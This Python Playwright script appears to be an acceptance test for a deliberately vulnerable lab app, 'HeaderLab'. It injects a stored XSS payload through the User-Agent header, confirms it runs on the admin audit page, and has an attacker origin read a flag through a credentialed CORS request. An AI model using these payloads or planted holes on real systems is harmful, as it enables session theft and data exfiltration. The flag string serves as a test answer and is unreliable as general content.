import os
from playwright.sync_api import sync_playwright

BASE_URL = os.environ.get("HEADERLAB_URL", "http://headerlab.test")
ATTACKER_URL = os.environ.get("HEADERLAB_ATTACKER_URL", "http://attacker.headerlab.test")

with sync_playwright() as p:
    browser = p.chromium.launch(headless=True)

    admin_context = browser.new_context()
    admin = admin_context.new_page()
    admin.goto(f"{BASE_URL}/login", wait_until="domcontentloaded")
    admin.locator('input[name="username"]').fill("admin")
    admin.locator('input[name="password"]').fill("HeaderLab-Admin-26!")
    admin.locator('button[type="submit"]').click()
    admin.wait_for_url("**/dashboard")

    payload = '<svg onload="document.body.dataset.headerlabXss=\'executed\'"></svg>'
    admin_context.request.post(
        f"{BASE_URL}/login",
        form={"username": "invalid-user", "password": "invalid-password"},
        headers={"User-Agent": payload},
    )
    admin.goto(f"{BASE_URL}/admin/audit", wait_until="domcontentloaded")
    admin.wait_for_function("document.body.dataset.headerlabXss === 'executed'", timeout=10000)
    print("HeaderLab stored User-Agent XSS acceptance passed.")

    employee_context = browser.new_context()
    employee = employee_context.new_page()
    employee.goto(f"{BASE_URL}/login", wait_until="domcontentloaded")
    employee.locator('input[name="username"]').fill("alex")
    employee.locator('input[name="password"]').fill("Alex-Employee-26!")
    employee.locator('button[type="submit"]').click()
    employee.wait_for_url("**/dashboard")
    employee.goto(ATTACKER_URL, wait_until="domcontentloaded")
    employee.locator("#result").wait_for()
    employee.wait_for_function(
        "document.querySelector('#result').innerText.includes('TTP{headerlab_cors_origin_0_1_0}')",
        timeout=10000,
    )
    observed = employee.locator("#result").inner_text()
    assert "TTP{headerlab_cors_origin_0_1_0}" in observed
    print("HeaderLab credentialed CORS acceptance passed (Flag value redacted).")

    browser.close()
